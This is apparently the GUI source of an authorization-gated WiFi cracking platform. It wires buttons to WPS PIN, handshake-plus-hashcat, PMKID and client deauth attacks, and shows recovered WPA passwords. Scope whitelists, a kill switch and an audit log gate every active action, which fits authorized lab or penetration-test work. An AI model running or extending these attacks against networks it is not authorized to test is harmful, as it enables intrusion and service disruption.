"""Tkinter dashboard v0.4 — counselor style + career-platform merge core (stdlib only).

v0.4 merge (user 2026-11-20 20:01: combine the two works, merge
core first so it can prepare for the 小考; other functions proceed
as originally planned):
  From the career platform's P0 governance (design drafts, adapted):
  1. Authorization gate upgrade — scope_list.txt carries an
     authorization header (id / not-before / expires / sha256);
     missing / expired / hash-mismatch => whole run refused.
  2. Kill Switch lock state — one-click stop LOCKS the platform;
     unlocking needs an explicit reason + a still-valid
     authorization (persistent in audit/lock.json).
  3. Audit isolation — append-only audit/audit.log with a hash
     chain (seq / prev_hash / entry_hash); write failure stops
     active actions (fail-closed).
  4. Report aligned to the 10-section template (report.py).
  5. Verification queue — failed tasks wait for human
     verification; unverified findings never enter the report.
  6. PTES stage tags + tool registry (vizcrack/tools.py).
  Defense auto intercept/lock/track is NOT built here either
  (career platform: design only) — the 防守 tab is a reserved
  placeholder, same as Web.

v0.3 restyle kept: dark navy #0f172a, cards #1e293b, soft green
#4ade80, tabs, badge '仅约定目标', red one-click stop.

No 8-minute rule on this platform (2026-11-20 13:53 correction):
top bar shows ELAPSED time, never a countdown; there is no
auto-stop. One-click stop is the only stop.
"""
from __future__ import annotations

import atexit
import glob
import os
import queue
import shutil
import signal
import subprocess
import threading
import time
import tkinter as tk
from tkinter import filedialog, ttk

from . import ai_bridge, nic, report
from .audit import AuditWriteError, AuditWriter
from .killswitch import KillSwitch
from .tools import ptes_stage_name
from .chains import (ChainRunner, ParallelRunner, WORDLIST,
                     deauth_command,
                     deauth_station_command, handshake_capture_command,
                     hashcat_command, hashcat_show_command,
                     hcxpcapngtool_convert_command,
                     parse_airodump_csv,
                     parse_hashcat_line, parse_reaver_line,
                     pmkid_capture_command, pmkid_convert_command,
                     pmkid_tools_present, redact_reaver_line,
                     sort_aps, sort_devices, validate_handshake_file,
                     validate_wps_pin, wps_command, wps_pin_command,
                     airodump_command, airodump_hop_command)
from .scope import Scope
from .state import TaskStore

# Top tabs (v0.4): 验证队列 and 防守（预留） added to the v0.3 five.
TABS = ("仪表盘", "WiFi安全实验", "漏洞管理", "验证队列", "实验报告",
        "防守（预留）", "Web（预留）")

# Counselor style (v0.3): dark navy, soft green accent — never pure
# #00ff00 over large areas (too neon); main text is light grey-white.
BG = "#0f172a"
CARD = "#1e293b"
BORDER = "#334155"
FG = "#e2e8f0"
GREEN = "#4ade80"
MUTED = "#94a3b8"
BLUE = "#0ea5e9"
BLUE_DARK = "#0284c7"
RED = "#ff2222"
DISABLED_BG = "#1e293b"
DISABLED_FG = "#64748b"
PANEL = CARD  # alias kept for older references in this file

DEVICE_COLUMNS = ("MAC", "厂商/OUI", "IP", "信号dBm", "连接AP",
                  "首次发现", "最后出现", "数据包数", "在线/离线", "标记")
DEVICE_WIDTHS = {"MAC": 150, "厂商/OUI": 70, "IP": 100, "信号dBm": 50,
                 "连接AP": 130, "首次发现": 170, "最后出现": 170,
                 "数据包数": 50, "在线/离线": 55, "标记": 55}
TASK_COLUMNS = ("ID", "SSID", "BSSID", "信道", "状态", "方法", "进度", "用时", "结果/下一步")
TASK_WIDTHS = {"ID": 50, "SSID": 120, "BSSID": 150, "信道": 50, "状态": 70,
               "方法": 110, "进度": 60, "用时": 60, "结果/下一步": 220}

DEMO_CSV = """BSSID, First time seen, Last time seen, channel, Speed, Privacy, Cipher, Auth, Power, # beacons, # IV, LAN IP, ID-length, ESSID, Key
60:CF:84:66:DE:1D, 2026-11-20 10:00:00, 2026-11-20 10:05:00, 6, 130, WPA2, CCMP, PSK, -44, 485, 32, 0.0.0.0, 8, asus3000,
60:CF:84:66:DE:1E, 2026-11-20 10:00:00, 2026-11-20 10:05:00, 36, 433, WPA2, CCMP, PSK, -75, 103, 5, 0.0.0.0, 10, asus3000-5G,
Station MAC, First time seen, Last time seen, Power, # packets, BSSID, Probed ESSIDs
48:8F:4C:81:C0:FE, 2026-11-20 10:01:00, 2026-11-20 10:05:00, -40, 120, 60:CF:84:66:DE:1D,
AA:BB:CC:11:22:33, 2026-11-20 10:02:00, 2026-11-20 10:04:30, -55, 48, 60:CF:84:66:DE:1D,
"""


def _oui(mac: str) -> str:
    return (mac or "")[:8].upper()


# Log bounds (v0.4.10): subprocess stdout is unbounded — a child
# printing in a tight loop used to grow the GUI log without limit
# (Kali 2026-11-24 09:57: while handshake task #2 ran, python3 sat
# at 99.1% CPU with RES 6.9 GB and the GUI froze; sandbox
# reproduction with a child printing ~100k lines/s through the
# handshake path grew the log to 1.52M lines / +585 MB, and the
# mainloop probe fired once in 155 s). The in-memory list and the
# Tk Text widget are both capped, each _tick drains only a bounded
# number of log lines (excess is dropped, never queued forever),
# and the producer drops lines when the UI queue is already deep.
# Task outcomes (task_done / progress / scan) are never dropped —
# only informational log lines are.
LOG_MAX_LINES = 2000
LOG_TRIM_CHUNK = 500
LOG_MAX_PER_TICK = 200
UI_QUEUE_LOG_MAX = 2000


def _remove_stale_file(path: str) -> None:
    """Delete a previous run's output file before regenerating it.

    A chain that only checks 'exists' after its convert step will
    happily hashcat a STALE .hc22000 when the new capture/convert
    produced nothing — the same class as the -01.cap bug (v0.4.7).
    Only files the chain itself regenerates (.hc22000, .pcapng)
    are removed here; captures (.cap) are evidence and stay.
    """
    try:
        if os.path.exists(path):
            os.remove(path)
    except OSError:
        pass


def newest_cap(prefix: str) -> str | None:
    """Newest <prefix>-NN.cap, or None.

    airodump-ng never overwrites an existing dump file: with a
    same-prefix -01 file already present it writes -02, then -03
    (Kali 2026-11-24 09:54: the post-deauth capture wrote
    -post-02.cap because -post-01.csv existed from the 08:53
    run). Hardcoding -01.cap misses on every repeat run of the
    same task id, so the chain would read the pre-deauth capture
    and report 'no handshake' even though the post capture caught
    one. Prefer the newest file by mtime.
    """
    cands = glob.glob(prefix + "-*.cap")
    if not cands:
        return None
    return max(cands, key=os.path.getmtime)


def _put_log_bounded(q: queue.Queue, line: str) -> None:
    """Put one log line on the UI queue, dropping it when the queue
    is already deep (v0.4.10).

    A chain subprocess can print in a tight loop; every line used
    to be queued and then inserted into the Tk Text widget, so a
    flooding child froze the GUI and grew the process without
    bound. Log lines are informational only — drop them past the
    cap. task_done / progress / scan items never go through here
    and are never dropped.
    """
    if q.qsize() > UI_QUEUE_LOG_MAX:
        return
    q.put(("log", line))


def _reap_scan_proc(proc: subprocess.Popen | None) -> None:
    """Terminate a scan airodump and reap it (v0.4.5).

    The scan may run via pkexec, which parents the real airodump — killing
    only the parent orphans a root airodump. The scan is started with
    start_new_session=True, so kill the whole process group instead.
    wait() also reaps an already-dead child: without it a dead airodump
    lingers as <defunct> while the GUI keeps claiming the scan is
    running (Kali 2026-11-23 23:38: zombie, no CSV at all).
    """
    if proc is None:
        return
    try:
        if proc.poll() is None:
            try:
                os.killpg(os.getpgid(proc.pid), signal.SIGTERM)
            except OSError:
                try:
                    proc.terminate()
                except OSError:
                    pass
            try:
                proc.wait(timeout=5)
            except subprocess.TimeoutExpired:
                try:
                    os.killpg(os.getpgid(proc.pid), signal.SIGKILL)
                except OSError:
                    pass
                try:
                    proc.wait(timeout=5)
                except Exception:
                    pass
        else:
            try:
                proc.wait(timeout=5)
            except Exception:
                pass
    except Exception:
        pass


def format_psk_detail_line(psk: str) -> str:
    """Task-detail line for a recovered PSK (v0.4.11).

    The PSK is shown ONLY in the GUI task-detail dialog — never
    in the scrolling log, the audit log, or tasks.db. The caller
    is responsible for keeping the line out of those places.
    """
    return f"WPA PSK（仅本窗口可见，勿截图外传）：{psk}"


def scan_prefix(now: float | None = None) -> str:
    """Per-run airodump output prefix (v0.4.3).

    airodump-ng never overwrites an existing dump file: with a fixed
    prefix it silently writes -02.csv, -03.csv, ... while a reader
    hard-coded to -01.csv stays on stale data. A timestamped prefix
    makes every scan run own a fresh -01.csv.
    """
    return f"/tmp/vizcrack-scan-{int(now if now is not None else time.time())}"


def _reap_stale_scan_procs() -> list[int]:
    """Kill orphaned platform scans left by a previous run (v0.4.7).

    Kali 2026-11-24 08:30: last night's live-scan airodump (PID
    488867) was still running at 101.8% CPU with 8h27m CPU time —
    the platform had been closed from the terminal (Ctrl+C / closing
    the terminal), which bypasses WM_DELETE_WINDOW, so _on_close
    never ran and the child survived. Only airodump-ng processes
    whose command line carries the platform's own scan prefix
    ('vizcrack-scan') AND whose parent is dead (ppid 1) are reaped:
    a live platform's scan has a live parent and is never touched,
    and a hand-run airodump (no --write prefix) is never touched.
    SIGKILL (kill -9) cannot be caught at all — this sweep is the
    only net for that case, and it runs at every launch.
    """
    reaped: list[int] = []
    try:
        out = subprocess.run(["ps", "-eo", "pid,ppid,args"],
                             capture_output=True, text=True,
                             timeout=10).stdout
    except (OSError, subprocess.TimeoutExpired):
        return reaped
    targets = []
    for line in out.splitlines():
        parts = line.split(None, 2)
        if len(parts) < 3:
            continue
        try:
            pid, ppid = int(parts[0]), int(parts[1])
        except ValueError:
            continue
        args = parts[2]
        if ("airodump-ng" in args and "vizcrack-scan" in args
                and ppid == 1 and pid != os.getpid()):
            targets.append(pid)
    for pid in targets:
        try:
            os.kill(pid, signal.SIGTERM)
        except OSError:
            continue
    deadline = time.time() + 2.0
    alive = list(targets)
    while alive and time.time() < deadline:
        alive = [p for p in alive
                 if _pid_alive(p)]
        if alive:
            time.sleep(0.1)
    for pid in alive:
        try:
            os.kill(pid, signal.SIGKILL)
        except OSError:
            pass
    for pid in targets:
        if not _pid_alive(pid):
            reaped.append(pid)
    return reaped


def _pid_alive(pid: int) -> bool:
    try:
        os.kill(pid, 0)
    except ProcessLookupError:
        return False
    except PermissionError:
        return True
    return True


def _install_close_handlers(dash: "Dashboard") -> None:
    """Close-path cleanup beyond the window X button (v0.4.7).

    WM_DELETE_WINDOW only fires when the window itself is closed.
    Closing the terminal, Ctrl+C, or kill (SIGTERM/SIGHUP) kills the
    process without it — that is how last night's airodump survived.
    The signal handler only sets a flag; the _tick loop (main
    thread, every 500 ms) does the real cleanup via _on_close, so no
    Tk call ever happens inside a signal handler. atexit is the last
    net: it kills the child processes directly (no Tk, no DB) for a
    plain interpreter exit.
    """
    def _request_close(signum, _frame):
        dash._close_requested.set()

    for sig in (signal.SIGINT, signal.SIGTERM, signal.SIGHUP):
        try:
            signal.signal(sig, _request_close)
        except (ValueError, OSError, AttributeError):
            pass

    def _emergency_reap() -> None:
        try:
            _reap_scan_proc(dash._scan_proc)
        except Exception:
            pass
        try:
            dash.parallel.stop_all()
        except Exception:
            pass

    atexit.register(_emergency_reap)


def _fmt_elapsed(seconds: float | None) -> str:
    if seconds is None:
        return "—"
    s = int(seconds)
    return f"{s // 60:02d}:{s % 60:02d}"


class Dashboard:
    def __init__(self, root: tk.Tk, scope: Scope, store: TaskStore,
                 demo: bool = False):
        self.root = root
        self.scope = scope
        self.store = store
        self.demo = demo
        self.parallel = ParallelRunner()
        self._ui_queue: queue.Queue = queue.Queue()
        self._log_lines: list[str] = []
        self._log_widget_lines = 0  # lines held by the log Text widget
        self.start_time = time.time()
        self.aps: list[dict] = []
        self.stations: list[dict] = []
        self._dev_sort = ("signal", False)
        self._scan_proc: subprocess.Popen | None = None
        self._scan_stop = threading.Event()
        self._close_requested = threading.Event()
        self._nic_labels: dict[str, tk.Label] = {}
        self._cracked_psk: dict[int, str] = {}
        # v0.4.11: attack + monitor interfaces picked by hardware
        # detection (driver/chipset/monitor capability), not assumed
        # wlan1/wlan1mon — the names stay as fallback when detection
        # yields nothing new.
        (self._attack_iface, self._monitor_iface,
         self._iface_reason) = nic.auto_select_interfaces()
        # v0.4 merge core: audit writer + Kill Switch lock (persistent).
        # Audit init failure is fail-closed: no active actions until
        # the audit log can be written.
        self._base_dir = os.path.dirname(os.path.dirname(os.path.abspath(__file__)))
        self.audit: AuditWriter | None = None
        self._audit_failed = False
        try:
            self.audit = AuditWriter(self._base_dir)
        except OSError as exc:
            self._audit_failed = True
            self._log_lines.append(f"审计初始化失败：{exc}，主动动作已停用。")
        self.killswitch = KillSwitch(self._base_dir, audit=self.audit)
        self._in_audit_fail = False
        root.title("可视化自动破解平台 v0.4.16 — 仅约定目标")
        root.configure(bg=BG)
        try:
            root.geometry("1280x900")
        except tk.TclError:
            pass
        self._build()
        self._load_demo_or_empty()
        # Startup authorization gate, written to the audit log.
        if self.scope.authorization_ok():
            self._audit_event("放行", action="启动时授权校验",
                              authorization_id=self.scope.auth_id,
                              authorization_sha256=self.scope.auth_sha256,
                              result="授权有效")
        else:
            self._audit_event("拒绝", action="启动时授权校验",
                              result=f"拒绝：{self.scope.auth_reason}")
            self.log(f"授权校验未通过：{self.scope.auth_reason}。主动动作已停用，"
                     "先重新授权（见 README：write_authorization）。")
        self._tick()
        self.root.protocol("WM_DELETE_WINDOW", self._on_close)
        stale = _reap_stale_scan_procs()
        if stale:
            self.log(f"已清理上次残留的扫描进程：{', '.join(map(str, stale))}"
                     "（上次关闭时没杀掉，见 v0.4.7 说明）。")

    # -- audit helpers (v0.4, fail-closed) -----------------------------------
    def _audit_event(self, event_type: str, **kwargs) -> bool:
        """Submit one audit event. Returns False when the audit
        writer is unavailable — callers must then fail closed."""
        if self.audit is None:
            return False
        try:
            kwargs.setdefault("authorization_id", self.scope.auth_id)
            kwargs.setdefault("authorization_sha256", self.scope.auth_sha256)
            self.audit.append(event_type, **kwargs)
            return True
        except AuditWriteError:
            return False

    def _audit_fail_closed(self, what: str) -> None:
        """Audit write failed: stop active actions at once (P0-2
        rule: 先执行、后补记不允许). Guarded against recursion —
        on_stop() itself audits."""
        if self._in_audit_fail:
            return
        self._in_audit_fail = True
        try:
            self._audit_failed = True
            self.log(f"审计写入失败：{what}。已停主动动作（失败关闭），先修审计再动手。")
            self._stop_all(lock=True)
        finally:
            self._in_audit_fail = False

    def _gate_active_action(self, action_name: str) -> tuple[bool, str]:
        """Shared gate for every active action (attack / scan /
        deauth): Kill Switch lock, authorization, audit health.
        Returns (allowed, reason)."""
        if self._audit_failed or self.audit is None:
            return False, "审计不可用：主动动作已停用，先修审计"
        if self.killswitch.is_locked():
            return False, "Kill Switch 已锁定：先解除锁定（需写明原因 + 授权有效）"
        if not self.scope.authorization_ok():
            return False, f"授权校验未通过：{self.scope.auth_reason}"
        return True, "放行"

    # -- layout ------------------------------------------------------------
    def _style(self) -> None:
        style = ttk.Style(self.root)
        try:
            style.theme_use("clam")
        except tk.TclError:
            pass
        style.configure("TFrame", background=BG)
        style.configure("TLabel", background=BG, foreground=FG,
                        font=("Monospace", 11))
        style.configure("TButton", background=CARD, foreground=FG,
                        font=("Monospace", 11))
        style.configure("Treeview", background=CARD, foreground=FG,
                        fieldbackground=CARD, font=("Monospace", 10),
                        rowheight=20)
        style.configure("Treeview.Heading", background=BORDER,
                        foreground=FG, font=("Monospace", 10, "bold"))
        style.map("Treeview", background=[("selected", BLUE_DARK)],
                  foreground=[("selected", "white")])
        style.configure("Vertical.TScrollbar", background=CARD)
        style.configure("Horizontal.TScrollbar", background=CARD)

    def _build(self) -> None:
        self._style()
        self._current_tab = "仪表盘"
        self.view_frames: dict[str, tk.Frame] = {}
        self.tab_buttons: dict[str, tk.Button] = {}

        # -- header: title + scope + badge + elapsed + red one-click stop --
        top = tk.Frame(self.root, bg=BG, highlightbackground=BORDER,
                       highlightthickness=1)
        top.pack(fill="x", padx=8, pady=(8, 4))
        tk.Label(top, text="可视化自动破解平台 v0.4.16", bg=BG, fg=FG,
                 font=("Monospace", 13, "bold")).pack(side="left", padx=8)
        scope_txt = "范围：" + "、".join(
            f"{e.ssid}({e.bssid})" for e in self.scope.entries) or "范围：未加载"
        if len(scope_txt) > 60:
            scope_txt = scope_txt[:60] + "…"
        tk.Label(top, text=scope_txt, bg=BG, fg=GREEN,
                 font=("Monospace", 10), wraplength=700,
                 justify="left").pack(side="left", padx=6)
        tk.Label(top, text="仅约定目标", bg=BLUE_DARK, fg="white",
                 font=("Monospace", 10, "bold"), padx=8, pady=2).pack(
                     side="left", padx=8)
        tk.Button(top, text="■ 一键停止", bg=RED, fg="white",
                  font=("Monospace", 12, "bold"), activebackground="#cc0000",
                  command=self.on_stop).pack(side="right", padx=6, pady=4)
        self.elapsed_lbl = tk.Label(top, text="已用时 00:00", bg=BG, fg=FG,
                                    font=("Monospace", 11))
        self.elapsed_lbl.pack(side="right", padx=12)
        # v0.4: Kill Switch lock state + unlock button (unlock needs
        # a reason + a still-valid authorization; see on_unlock).
        self.lock_lbl = tk.Label(top, text="", bg=BG, fg=GREEN,
                                 font=("Monospace", 11, "bold"))
        self.lock_lbl.pack(side="right", padx=6)
        self.unlock_btn = tk.Button(top, text="解锁", bg=CARD, fg=FG,
                                    font=("Monospace", 11),
                                    command=self.on_unlock)
        self.unlock_btn.pack(side="right", padx=6, pady=4)
        self._refresh_lock_state()

        # -- top tabs (counselor style) --
        tabs = tk.Frame(self.root, bg=BG)
        tabs.pack(fill="x", padx=8, pady=2)
        for name in TABS:
            btn = tk.Button(tabs, text=name, bg=CARD, fg=FG,
                            font=("Monospace", 11, "bold"),
                            activebackground=BLUE_DARK,
                            command=lambda n=name: self._show_tab(n))
            btn.pack(side="left", padx=3, pady=2)
            self.tab_buttons[name] = btn

        # -- stat cards: 4 cards, success card has a progress bar --
        mid = tk.Frame(self.root, bg=BG)
        mid.pack(fill="x", padx=8, pady=4)
        self.stat_lbls: dict[str, tk.Label] = {}
        self.success_bar = None
        self.success_bar_fill = None
        for key in ("已发现", "攻击中", "已破解", "成功率"):
            card = tk.Frame(mid, bg=CARD, highlightbackground=BORDER,
                            highlightthickness=1)
            card.pack(side="left", padx=4, pady=2, fill="x", expand=True)
            tk.Label(card, text=key, bg=CARD, fg=MUTED,
                     font=("Monospace", 10)).pack(anchor="w", padx=8, pady=(4, 0))
            lbl = tk.Label(card, text="0", bg=CARD, fg=GREEN,
                           font=("Monospace", 18, "bold"))
            lbl.pack(anchor="w", padx=8)
            self.stat_lbls[key] = lbl
            if key == "成功率":
                bar = tk.Canvas(card, bg=CARD, height=8,
                                highlightthickness=0)
                bar.pack(fill="x", padx=8, pady=(0, 6))
                self.success_bar = bar
                self.success_bar_fill = bar.create_rectangle(0, 0, 0, 8, fill=BLUE, outline="")

        self.preflight_lbl = tk.Label(
            self.root, text="", bg=BG, fg=GREEN, font=("Monospace", 10),
            anchor="w", justify="left", wraplength=1250)
        self.preflight_lbl.pack(fill="x", padx=10)
        self._refresh_preflight()

        # -- views container (tabs switch which view is shown) --
        views = tk.Frame(self.root, bg=BG)
        views.pack(fill="both", expand=True, padx=8, pady=4)
        for name in TABS:
            frame = tk.Frame(views, bg=BG)
            self.view_frames[name] = frame
        self._build_dashboard_view(self.view_frames["仪表盘"])
        self._build_wifi_view(self.view_frames["WiFi安全实验"])
        self._build_vuln_view(self.view_frames["漏洞管理"])
        self._build_queue_view(self.view_frames["验证队列"])
        self._build_report_view(self.view_frames["实验报告"])
        self._build_defense_view(self.view_frames["防守（预留）"])
        self._build_web_view(self.view_frames["Web（预留）"])
        self._show_tab("仪表盘")

        # -- live log: always visible at the bottom --
        tk.Label(self.root, text="日志", bg=BG, fg=FG,
                 font=("Monospace", 10, "bold")).pack(anchor="w", padx=8)
        self.log_text = tk.Text(self.root, bg=CARD, fg=FG, height=7,
                                font=("Monospace", 10))
        self.log_text.pack(fill="both", expand=True, padx=8, pady=(0, 8))
        self.log("平台启动 v0.4.16（导员样式 + 职业平台合并核）。范围已加载，仅约定目标。")
        if self.demo:
            self.log("演示模式：样例数据，不执行任何真实攻击。")

    def _refresh_lock_state(self) -> None:
        """Header lock indicator + unlock button state (v0.4)."""
        locked = self.killswitch.is_locked()
        if locked:
            self.lock_lbl.config(text="● 已锁定", fg=RED)
            self.unlock_btn.config(state="normal")
        else:
            self.lock_lbl.config(text="○ 未锁定", fg=GREEN)
            self.unlock_btn.config(state="disabled")

    def on_unlock(self) -> None:
        """Kill Switch recovery: explicit unlock + reason + a
        still-valid authorization (all three, or stay locked)."""
        if not self.killswitch.is_locked():
            self._alert("解除锁定", "当前未锁定，无需解除。")
            return
        reason = self._ask_text(
            "解除锁定", "写明解除原因（将记入审计日志）：")
        if reason is None:
            self.log("解除锁定已取消。")
            return
        if not (reason or "").strip():
            self._alert("解除锁定失败", "必须写明解除原因，否则保持锁定。")
            return
        ok, msg = self.killswitch.unlock(
            reason.strip(), authorization_ok=self.scope.authorization_ok(),
            authorization_id=self.scope.auth_id,
            authorization_sha256=self.scope.auth_sha256)
        if not ok:
            self._alert("解除锁定失败", msg)
            self.log(f"解除锁定被拒：{msg}")
            return
        self.log(f"Kill Switch 已解除锁定：{reason.strip()}")
        self._refresh_lock_state()

    def _show_tab(self, name: str) -> None:
        """Switch the middle view; all in one window, no browser."""
        self._current_tab = name
        for tab, frame in self.view_frames.items():
            if tab == name:
                frame.pack(fill="both", expand=True)
            else:
                frame.pack_forget()
        for tab, btn in self.tab_buttons.items():
            if tab == name:
                btn.configure(bg=BLUE, fg="white")
            elif tab in ("Web（预留）", "防守（预留）"):
                btn.configure(bg=CARD, fg=MUTED)
            else:
                btn.configure(bg=CARD, fg=FG)
        if name == "漏洞管理":
            self._refresh_tasks()
        elif name == "验证队列":
            self._refresh_queue()
        elif name == "实验报告":
            self._refresh_report_view()

    # -- dashboard view: 3 columns (counselor layout) ----------------------
    def _build_dashboard_view(self, parent: tk.Frame) -> None:
        # Left: AP list + scope whitelist.
        left = tk.Frame(parent, bg=CARD, highlightbackground=BORDER,
                        highlightthickness=1)
        left.pack(side="left", fill="both", expand=False, padx=(0, 4))
        tk.Label(left, text="AP 列表（点选）", bg=CARD, fg=FG,
                 font=("Monospace", 11, "bold")).pack(anchor="w", padx=6, pady=4)
        # Dashboard has its own AP listbox; it mirrors the WiFi view's
        # listbox (two widgets, synced selection — Tk cannot safely
        # reparent one widget between two views).
        self.dash_ap_list = tk.Listbox(left, bg=CARD, fg=FG, width=34,
                                       font=("Monospace", 10),
                                       highlightbackground=BORDER,
                                       selectbackground=BLUE_DARK,
                                       exportselection=False)
        self.dash_ap_list.pack(fill="both", expand=True, padx=6, pady=2)
        self.dash_ap_list.bind("<<ListboxSelect>>", self._on_dash_ap_select)
        tk.Label(left, text="范围白名单", bg=CARD, fg=MUTED,
                 font=("Monospace", 10, "bold")).pack(anchor="w", padx=6, pady=(6, 0))
        scope_txt = "\n".join(
            f"  {e.ssid}  {e.bssid}" for e in self.scope.entries) or "  （未加载）"
        tk.Label(left, text=scope_txt, bg=CARD, fg=GREEN,
                 font=("Monospace", 9), justify="left").pack(anchor="w", padx=6, pady=2)

        # Middle: status-distribution bars + recent tasks table.
        middle = tk.Frame(parent, bg=CARD, highlightbackground=BORDER,
                          highlightthickness=1)
        middle.pack(side="left", fill="both", expand=True, padx=4)
        tk.Label(middle, text="任务状态分布", bg=CARD, fg=FG,
                 font=("Monospace", 11, "bold")).pack(anchor="w", padx=6, pady=4)
        self.dist_canvas = tk.Canvas(middle, bg=CARD, height=96,
                                     highlightthickness=0)
        self.dist_canvas.pack(fill="x", padx=6)
        tk.Label(middle, text="最近任务", bg=CARD, fg=FG,
                 font=("Monospace", 11, "bold")).pack(anchor="w", padx=6, pady=(6, 0))
        recent_cols = ("ID", "SSID", "状态", "方法", "进度")
        self.recent_tree = ttk.Treeview(middle, columns=recent_cols,
                                        show="headings", height=6)
        for col, w in zip(recent_cols, (50, 140, 70, 110, 60)):
            self.recent_tree.heading(col, text=col)
            self.recent_tree.column(col, width=w, anchor="w", stretch=True)
        self.recent_tree.pack(fill="both", expand=True, padx=6, pady=4)

        # Right: today's tasks + AI panel + blue primary button.
        right = tk.Frame(parent, bg=CARD, highlightbackground=BORDER,
                         highlightthickness=1)
        right.pack(side="left", fill="both", expand=False, padx=(4, 0))
        tk.Label(right, text="今日任务", bg=CARD, fg=FG,
                 font=("Monospace", 11, "bold")).pack(anchor="w", padx=6, pady=4)
        self.today_list = tk.Listbox(right, bg=CARD, fg=FG, width=34,
                                     font=("Monospace", 10),
                                     highlightbackground=BORDER,
                                     selectbackground=BLUE_DARK,
                                     exportselection=False)
        self.today_list.pack(fill="both", expand=True, padx=6, pady=2)
        tk.Label(right, text="AI 诊断（一句）", bg=CARD, fg=MUTED,
                 font=("Monospace", 10)).pack(anchor="w", padx=6, pady=(6, 0))
        self.ai_lbl = tk.Label(right, text="AI 未诊断", bg=CARD, fg=FG,
                               font=("Monospace", 10), wraplength=280,
                               justify="left")
        self.ai_lbl.pack(anchor="w", padx=6)
        tk.Button(right, text="AI 分析", bg=CARD, fg=FG,
                  command=self.on_ai_diagnose).pack(anchor="w", padx=6, pady=2)
        tk.Button(right, text="进入 WiFi 安全实验 →", bg=BLUE, fg="white",
                  font=("Monospace", 11, "bold"), activebackground=BLUE_DARK,
                  command=lambda: self._show_tab("WiFi安全实验")).pack(
                      fill="x", padx=6, pady=8)

    def _refresh_distribution(self) -> None:
        """Horizontal status bars (middle column): cracked green,
        attacking blue, failed red, other grey."""
        c = self.dist_canvas
        if c is None:
            return
        c.delete("all")
        stats = self.store.stats()
        rows = (("已破解", stats["cracked"], GREEN),
                ("攻击中", stats["attacking"], BLUE),
                ("失败", stats["failed"], RED),
                ("待扫描/已发现", stats["found"], MUTED))
        total = max(1, sum(v for _n, v, _c in rows))
        y = 6
        for name, count, color in rows:
            c.create_text(4, y + 8, anchor="w", text=f"{name} {count}",
                          fill=FG, font=("Monospace", 10))
            w = max(4, int(220 * count / total))
            c.create_rectangle(130, y, 130 + w, y + 14, fill=color, outline="")
            y += 22

    def _refresh_recent_and_today(self) -> None:
        tasks = self.store.list_tasks()[:6]
        for row in self.recent_tree.get_children():
            self.recent_tree.delete(row)
        for t in tasks:
            self.recent_tree.insert("", "end", values=(
                t["id"], t["ssid"], t["state"], t["method"],
                f"{t.get('progress') or 0:.0f}%"))
        self.today_list.delete(0, "end")
        for t in tasks:
            self.today_list.insert("end",
                                   f"#{t['id']} {t['ssid']} {t['state']} {t['method']}")
        if not tasks:
            self.today_list.insert("end", "（今日暂无任务）")

    # -- WiFi view: AP + device list, attack buttons, NIC, charts ----------
    def _build_wifi_view(self, parent: tk.Frame) -> None:
        wifi = tk.Frame(parent, bg=BG)
        wifi.pack(fill="both", expand=True)
        left = tk.Frame(wifi, bg=BG)
        left.pack(side="left", fill="both", expand=False)
        tk.Label(left, text="AP 列表（点选）", bg=BG, fg=FG,
                 font=("Monospace", 10, "bold")).pack(anchor="w")
        self.ap_list = tk.Listbox(left, bg=CARD, fg=FG, width=34,
                                  font=("Monospace", 10),
                                  highlightbackground=BORDER,
                                  selectbackground=BLUE_DARK,
                                  exportselection=False)
        self.ap_list.pack(fill="both", expand=True)
        self.ap_list.bind("<<ListboxSelect>>", self._on_ap_select)
        right = tk.Frame(wifi, bg=BG)
        right.pack(side="left", fill="both", expand=True, padx=(6, 0))
        tk.Label(right, text="连接设备列表（默认可见，无需再点）",
                 bg=BG, fg=FG, font=("Monospace", 10, "bold")).pack(anchor="w")
        dev_frame = tk.Frame(right, bg=BG)
        dev_frame.pack(fill="both", expand=True)
        self.dev_tree = ttk.Treeview(dev_frame, columns=DEVICE_COLUMNS,
                                     show="headings", height=8)
        for col in DEVICE_COLUMNS:
            self.dev_tree.heading(col, text=col,
                                  command=lambda c=col: self._on_dev_sort(c))
            # stretch=False + minwidth=width: Tk must not squeeze the
            # date columns when the table is wider than the window —
            # the horizontal scrollbar handles the overflow instead.
            self.dev_tree.column(col, width=DEVICE_WIDTHS.get(col, 90),
                                 anchor="w", stretch=False,
                                 minwidth=DEVICE_WIDTHS.get(col, 90))
        vsb = ttk.Scrollbar(dev_frame, orient="vertical", command=self.dev_tree.yview)
        hsb = ttk.Scrollbar(dev_frame, orient="horizontal", command=self.dev_tree.xview)
        self.dev_tree.configure(yscrollcommand=vsb.set, xscrollcommand=hsb.set)
        self.dev_tree.grid(row=0, column=0, sticky="nsew")
        vsb.grid(row=0, column=1, sticky="ns")
        hsb.grid(row=1, column=0, sticky="ew")
        dev_frame.grid_rowconfigure(0, weight=1)
        dev_frame.grid_columnconfigure(0, weight=1)
        self.dev_tree.bind("<<TreeviewSelect>>", self._on_dev_select)

        # Attack buttons: selected AP + human confirm before queueing.
        atk = tk.Frame(parent, bg=BG)
        atk.pack(fill="x", pady=2)
        tk.Button(atk, text="开始 WPS", bg=CARD, fg=FG,
                  command=lambda: self._start_attack("wps")).pack(side="left", padx=2)
        tk.Button(atk, text="开始 WPS -p", bg=CARD, fg=FG,
                  command=lambda: self._start_attack("wps-pin")).pack(side="left", padx=2)
        tk.Button(atk, text="开始 握手+hashcat", bg=CARD, fg=FG,
                  command=lambda: self._start_attack("handshake")).pack(side="left", padx=2)
        pmkid_ok, _ = pmkid_tools_present()
        tk.Button(atk, text="开始 PMKID", bg=CARD, fg=FG,
                  state="normal" if pmkid_ok else "disabled",
                  command=lambda: self._start_attack("pmkid")).pack(side="left", padx=2)
        tk.Button(atk, text="对选中设备 deauth", bg=CARD, fg=FG,
                  command=self._deauth_selected_station).pack(side="left", padx=2)
        tk.Button(atk, text="开始实时扫描", bg=CARD, fg=FG,
                  command=self._start_live_scan).pack(side="left", padx=2)
        tk.Button(atk, text="重建监听口", bg=CARD, fg=FG,
                  command=self._rebuild_monitor).pack(side="left", padx=2)
        tk.Button(atk, text="停止实时扫描", bg=CARD, fg=FG,
                  command=self._stop_live_scan).pack(side="left", padx=2)
        tk.Button(atk, text="导出报告/证据包", bg=CARD, fg=FG,
                  command=self._export_report).pack(side="left", padx=2)
        tk.Button(atk, text="历史归档", bg=CARD, fg=FG,
                  command=self._show_history).pack(side="left", padx=2)

        # NIC panel (v0.4.11): rows built from detected interfaces,
        # not the hardcoded four names — on another machine the card
        # names differ. Each row shows name/mode/channel/state plus
        # driver/chipset/role/monitor/injection. eth0 is visibly grey:
